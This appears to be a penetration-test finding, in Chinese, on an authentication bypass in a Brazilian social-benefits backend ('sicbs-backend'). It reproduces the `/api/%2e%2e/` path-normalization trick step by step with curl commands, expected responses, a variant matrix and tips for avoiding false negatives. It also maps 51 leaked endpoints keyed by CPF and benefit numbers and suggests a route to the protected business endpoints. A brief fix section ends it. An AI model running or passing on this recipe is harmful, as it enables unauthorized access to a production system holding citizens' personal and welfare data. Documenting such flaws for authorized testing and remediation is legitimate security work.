# sicbs-backend：/api 前缀 Bearer 门禁的路径归一化绕过

## 结论

目标站 `https://<PORTAL_HOST>` 的整个 `/api` 前缀被边缘（Azion）前置 Bearer JWT 门禁保护：
任意 `/api/*`（**含不存在的路径**）无 token 恒 `401` + `content-length: 0` + `www-authenticate: Bearer`
+ `request-context: appId=...`。

但门禁按**归一化后**的路径匹配，而后端按原始路径解析：
`/api/%2e%2e/<x>` → 归一化为 `/<x>` → **不落在 `/api` 前缀内 → 直接放行到后端根**。

结果（全部匿名、零 Cookie、零 Authorization）：

| 请求 | 结果 | 泄露内容 |
|---|---|---|
| `GET /api/%2e%2e/swagger` | 200 / 73191B / application/json | OpenAPI 3.0.3，`info.title=sicbs-backend API`，`version=1.33.4`，**51 条业务接口** |
| `GET /api/%2e%2e/health` | 200 / 909B | `status=UP`、`version=1.33.4`、`activeProfile=prod`、`environment=PRD`、数据库连接健康态 `{"<default>":"UP"}` |
| `GET /api/%2e%2e/` | 200 / 4952B | 欢迎页 `<title>sicbs-backend - 1.0.0-SNAPSHOT</title>`（构件标识） |

而真实业务接口仍在门禁内：
`GET /api/informacoes-sociais/pessoas-naturais/detalhes`（无 token）→ `401 / 0B`。
本轮**未取得任何客户数据**，定性为中危：鉴权绕过 + 接口地图/运行配置泄露。

## 前置条件

1. 目标 443 可达，`/api` 前缀整体有 Bearer 门禁（前置边缘或网关层）。
2. 客户端能发送未被本地归一化的 `%2e%2e` → **`curl --path-as-is` 必带**。
3. 本机挂系统代理 / fake-ip 时必须 `--noproxy '*'`；建议 `--resolve` 钉住源站，避免 CDN 或代理页造成假 200。
4. 无需任何账号、Cookie、Bearer token。

## 复现命令

```bash
H=<PORTAL_HOST>
IP=<ORIGIN_IP>

# 0) 基线：证明 /api 是整前缀门禁（随机路径与真实路径 401 逐字节同构）
curl -sS -k --noproxy '*' --path-as-is --resolve "$H:443:$IP" \
  -A "$UA" -D- -o /dev/null "https://$H/api/zzznotexist9f2a"
# 期望：HTTP/2 401，content-length: 0，
#       www-authenticate: Bearer
#       request-context: appId=xxxxxxxx-....（与真实 /api 路径完全一致）

# 1) 绕过门禁读后端 OpenAPI 规范
curl -sS -k --noproxy '*' --path-as-is --resolve "$H:443:$IP" \
  -A "$UA" -o swagger.json -w '%{http_code} %{size_download} %{content_type}\n' \
  "https://$H/api/%2e%2e/swagger"
# 期望：200 73191 application/json;charset=UTF-8
python3 -c "import json;d=json.load(open('swagger.json'));print(d['info'],len(d['paths']))"
# 期望：{'title': 'sicbs-backend API', 'version': '1.33.4'} 51

# 2) 运行配置
curl -sS -k --noproxy '*' --path-as-is --resolve "$H:443:$IP" \
  "https://$H/api/%2e%2e/health"
# {"status":"UP","checks":[{"name":"Application context health check",
#   "data":{"version":"1.33.4","activeProfile":"prod","environment":"PRD"}},
#  {"name":"Database connections health check","data":{"<default>":"UP"}}]}

# 3) 欢迎页 / 构件版本
curl -sS -k --noproxy '*' --path-as-is --resolve "$H:443:$IP" "https://$H/api/%2e%2e/"
# 200 / 4952B / <title>sicbs-backend - 1.0.0-SNAPSHOT</title>

# 4) 对照：业务接口仍在门禁内
curl -sS -k --noproxy '*' --path-as-is --resolve "$H:443:$IP" -D- -o /dev/null \
  "https://$H/api/informacoes-sociais/pessoas-naturais/detalhes"
# 401 / 0B / www-authenticate: Bearer
```

## 判据（缺一不可）

- 基线是 **401 + 0 字节 + `www-authenticate: Bearer`**，且随机 `/api` 路径与真实 `/api` 路径响应逐字节同构
  → 说明是「前缀整门禁」，不是应用层 404/405 兜底（否则没有可绕的东西）。
- 绕过请求返回 **200 且 body 可 `json.load`**（或 HTML 含后端服务名），
  `content-type` 不是 `text/html` 的 SPA 回落。SPA 回落是最常见假阳性。
- 业务端点对照仍 401 → 定性为信息泄露/鉴权绕过；若业务端点也 200 出数据，另立高危条目。

## 变体矩阵（实测，同目标）

| 路径 | 结果 | 说明 |
|---|---|---|
| `/api/%2e%2e/swagger` | **200 / 73191** | 绕过成立 |
| `/api/%2e%2e/health` | **200 / 909** | 绕过成立 |
| `/api/%2e%2e/` | **200 / 4952** | 绕过成立 |
| `/api/%2e%2e/actuator/health` | 404 / 55B | 后端无 actuator 前缀，非 Spring Boot Actuator 暴露 |
| `/api/%2e%2e/docs` | 404 / 55B | 规范不在 /docs |
| `/api/./informacoes-sociais/...`（单点） | 401 | 单点仍落在 /api 前缀内 |
| `/api/.../detalhes.`（尾随点） | 401 | 不改变前缀判定 |
| `/api/.../detalhes%20`（尾随空格） | 401 | 同上 |
| `/api/..;/actuator/health`（矩阵参数） | 400 | 边缘直接拒 |
| `/api%2fhealth`、`/%61pi/health` | 连接级失败 | 编码斜杠/编码首字母不被接受 |

结论：本目标只有 **`%2e%2e` 归一化越出前缀** 这一条路有效，其余编码变体均为阴性。

## 泄露的 51 条接口清单（摘自 `/api/%2e%2e/swagger`，供后续授权测试定面）

以 CPF/NIS/NB 为键的查询面：

```
GET /api/cadastro-receita/pessoas-fisicas/{cpf}
GET /api/informacoes-sociais/pessoas-naturais
GET /api/informacoes-sociais/pessoas-naturais/{cpf}
GET /api/informacoes-sociais/pessoas-naturais/detalhes
GET /api/informacoes-sociais/pessoas-naturais/detalhes/pdf
GET /api/informacoes-sociais/pessoas-naturais/prevalentes
GET /api/informacoes-sociais/pessoas-naturais/prevalentes/{cpf}
GET /api/nsgd/contas/v1
GET /api/nsgd/contas/v1/{cpf}
GET /api/nsgd/contas/v2
GET /api/inss/beneficios
GET /api/inss/beneficios/{cpf}
GET /api/inss/beneficios/{cpf}/parcelas/{nb}
GET /api/inss/beneficios/{id}/parcelas
GET /api/inss/beneficios/{nb}/beneficiarios
GET /api/inss/demonstrativos-mensais/{beneficio}[/html|/pdf]
GET /api/inss/informe-rendimentos/{beneficio}[/html|/pdf]
GET /api/inss/antecipacao-parcelas/{beneficio}
```

写面（PUT/POST）：

```
PUT  /api/informacoes-sociais/pessoas-naturais/detalhes/{nis}   # Validar CPF no SIISO (por NIS)
PUT  /api/inss/antecipacao-parcelas
POST /api/inss/beneficios/{nb}/vinculos
POST /api/inss/beneficios/{nb}/portabilidades
POST /api/inss/beneficios/{nb}/portabilidades/{cpf}
```

福利计划查询面（参数多为 `{referencia}`=年份/批次）：

```
GET /api/abono-salarial/parcelas/{referencia}
GET /api/auxilio-extraordinario-pescador/parcelas/{referencia}
GET /api/bolsa-verde/parcelas/{referencia}
GET /api/pe-de-meia/parcelas/{referencia}
GET /api/pis-pasep/parcelas/{referencia}
GET /api/pronasci/parcelas/{referencia}
GET /api/seguro-desemprego/parcelas
GET /api/sipas/parcelas
GET /api/maes-de-pernambuco/parcelas/{referencia}
GET /api/outros-beneficios/parcelas/{codigo}/{referencia}
GET /api/gas-do-povo/parcelas/{referencia}
GET /api/gas-do-povo/revendas
GET /api/gas-do-povo/revendas/pdf
GET /api/gas-do-povo/revendas/situacao-cadastral[/csv|/pdf]
GET /api/gas-do-povo/revendas/situacao-cadastral/{cnpj}[/pdf]
```

其它：

```
GET /api/cache/{name}          # 缓存区创建时间（可探测发布节奏）
GET /api/funcionalidades       # 系统功能开关/清单
GET /api/funcionalidades/{id}
GET /api/informacoes-corporativas/bairros
GET /api/informacoes-corporativas/municipios
GET /api/informacoes-corporativas/logradouros/{cep}
```

完整结构与参数从 `/api/%2e%2e/swagger` 现拉即可，不要照抄本清单（规范随构件版本变化）。

## 失败时的常见原因

1. **忘记 `--path-as-is`**：curl 自己把 `%2e%2e` 归一化为上一级，请求变成正常路径，恒 401 —— 本类第一假阴性来源。
2. **走了代理 / CDN 落地域**：拿到代理页或 WAF 页的 200，body 不是 JSON。必须 `--noproxy '*'`，必要时 `--resolve` 直连源站。
3. **只看状态码**：SPA 的 index.html 回落也会 200。必须验证 `content-type` + `json.load` 成功 + `info.title` 是后端服务名。
4. **路径猜错**：`/swagger`、`/v3/api-docs`、`/v2/api-docs`、`/swagger-ui/index.html` 逐个试；本项目规范在 `/swagger`。
5. **双层前缀**：若试图经绕过直接打业务接口，注意后端真实路径本身含 `/api`（`/api/informacoes-sociais/...`），把 `%2e%2e` 拼在前面会得到 `/<业务路径>` → 404/401；要打业务面需构造 `/api/%2e%2e/api/<...>`（本条未实测，业务面另由应用层 JWT 保护）。

## 修复方向

在门禁层统一用「归一化后路径」判定前缀，并对含 `.`/`%2e` 段的请求直接 400；或把后端根路径排除出公网路由（swagger/health/welcome 仅内网可达）。